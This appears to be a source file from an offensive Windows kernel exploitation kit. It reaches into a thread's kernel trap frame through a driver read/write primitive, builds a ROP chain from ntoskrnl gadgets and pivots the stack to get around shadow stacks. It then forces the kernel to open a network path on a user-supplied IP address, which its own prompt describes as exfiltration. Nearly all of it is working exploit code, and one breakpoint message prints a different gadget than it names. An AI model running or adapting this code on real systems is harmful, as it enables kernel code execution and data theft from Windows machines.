#include "kit.h"
#include <iostream>
#include <string>
using namespace std; //shut up c lords idc i like stds

void Kit::FrameEdit() {
   //this is the exact same as the rop chain setup for the begining. 
    printf("Entering frame editing , spawning dummy thread.\n");

    HANDLE getthreadHandle = createdummyThread();
    printf("Thread handle: %llx\n", (UINT64)getthreadHandle); //compiler needs to shut it idc ab no stupid warning

    DWORD tid = GetThreadId(getthreadHandle);
    if (getthreadHandle == (HANDLE)-1)
    {
        printf("[-] Error! Couldn't create the \"dummy thread\". Error: 0x%lx\n", GetLastError()); //this has never hit lol but thanks connar mcgar for more code
        return;
    }
    printf("[+] Created the dummy thread!\n");

    Sleep(50);

    UINT64 kthread = tidfinder(tid);
    printf("tid found (same as kthread/ethread struct here): %llx\n", kthread);

    UINT64 frameaddr;
    driver.Read(&frameaddr, kthread + offsets.KT_TrapFrame, 0x8);
    printf("stack frame found at: %llx\n", frameaddr);
    printf("nt (ntoskrnl) is at : %llx\n", offsets.NTOSKRNLbase);

    UINT64 scratch = offsets.NTOSKRNLbase + offsets.NTOSKRNLdata + 0x80000; //where we can write just fine. this is .data of nt. It's huge, and has 1.7mb free space. 
    printf("Using .data section of ntsokrnl for scratch at nt+%llx, placing the scratch pad  at: %llx \n", offsets.NTOSKRNLdata+0x80000, scratch);

    string input;
    printf("Enter target ip or information to xfil to lan\n");
    getline(cin, input); //grab input plus spaces

    setupFrameEdit(scratch, frameaddr, input.c_str()); //convert to cstring
    printf("Starting frame editing\n");

    ResumeThread(getthreadHandle);
    printf(" Run tcpdump on server if this is finishing with no connection.\n");

    UINT64 rHandle, rIOSbeg, rIOSend;
    driver.Read(&rHandle, scratch + 0x80, 0x8);
    driver.Read(&rIOSbeg, scratch + 0x88, 0x8);
    driver.Read(&rIOSend, scratch + 0x90, 0x8);
    printf("Returned handle: %llx, Returned IOstatus begining: %llx, Returned IOstatus end: %llx. These are all likely 0.\n", rHandle, rIOSbeg, rIOSend); //leave this if we change the syscall later we will want to return these feilds. 
}

void Kit::setupFrameEdit(UINT64 scratch, UINT64 stackbase, const char* ipAddress) {
    //set rax and call rax.
    driver.Write(stackbase + 0x30, offsets.ZwOpenFile + offsets.NTOSKRNLbase); // rax, immedinatly jump to openfile. 
    driver.Write(stackbase + 0x168, offsets.NTOSKRNLbase + offsets.GADGET_jmp_rax); //rip, call rax to bypass shadow stacks and get a return address.

    UINT64 newrsp = stackbase - 0x1000; //moves stack really really far forward. 

    UINT64 returnSlot = newrsp - 0x8; //create a fake call, pushing this fake stack in the return address. 
    driver.Write(stackbase + 0x180, returnSlot); //rsp rewrite with pop rsp ret gadget. 

    UINT64 pivotGadget = offsets.NTOSKRNLbase + offsets.GADGET_pop_rsp_ret; // pop rsp; ret
    driver.Write(returnSlot, pivotGadget); //push the address of the pivot gadget to the stack. The next return will grab this address. 

    UINT64 originalRSP = stackbase + 0x190; // this location holds the actual stack values of the thread
    UINT64 safeResumeRSP = originalRSP + 0x58; //moving stack up a bit so it does not get overwrititen upon resume. 
    driver.Write(newrsp, safeResumeRSP); //places the safe function to jump to that will not blue screen on the fake stack. 


    // now we edit the actual values of the stack frame 
    // RCX, RDX, R8, R9 are for ZwOpenFile
    driver.Write(stackbase + 0x38, scratch + 0x80);      // RCX, setting it to the handle. location
    driver.Write(stackbase + 0x40, 0x0000000080100000);  // RDX, setting it to desired access. 
    driver.Write(stackbase + 0x48, scratch + 0x50);      // R8, object attributes section we carved out earlier
    driver.Write(stackbase + 0x50, scratch + 0x88);      // R9, Status block that does not really matter but we dont want to mangle anything. 

    //these are arguments for ZwOpenFile. when call RAX occurs, hardware pushed 8 bytes . 
    // RSP becomes newrsp - 8. 
    //ZWopenFile looks for arguments at RSP + 0x28 and +0x30. so we subtract 8 because we are using that call to pivot. 
    driver.Write(newrsp + 0x20, 0x7); //i dont remember any
    driver.Write(newrsp + 0x28, 0x20); //syncronus

    wchar_t devPath[512] = { 0 };
    swprintf(devPath, 512, L"\\Device\\Mup\\%hs\\SYSVOL", ipAddress);

    size_t pathLenBytes = (wcslen(devPath) + 1) * 2;
    size_t qwordCount = (pathLenBytes + 7) / 8;
    for (size_t i = 0; i < qwordCount; i++) {
        driver.Write((scratch + 0x100) + (i * 8), ((UINT64*)devPath)[i]);
    }

    //update the string length length
    WORD len = (WORD)(wcslen(devPath) * 2);
    WORD maxLen = len + 2;
    UINT64 lengthFlags = ((UINT64)maxLen << 16) | len;
    driver.Write(scratch + 0x40, lengthFlags);

    driver.Write(scratch + 0x48, scratch + 0x100);     // buffer address
    driver.Write(scratch + 0x50, 0x30);   //length of string
    driver.Write(scratch + 0x58, 0);  // root directory
    driver.Write(scratch + 0x60, scratch + 0x40); // object name
    driver.Write(scratch + 0x68, 0x240); // object attributes (insensitive)
    driver.Write(scratch + 0x70, 0);  // security descriptor (null)
    driver.Write(scratch + 0x78, 0);  // securityqualityofservice(null)

    printf("Might want to bp at jmp rax, first gadget, at %llx\n", offsets.GADGET_jmp_rax+offsets.NTOSKRNLbase);
    printf("Or set breakpoint at pop rsp; ret (second gadget) at %llx\n\n", offsets.GADGET_pop_rcx_ret + offsets.NTOSKRNLbase);
}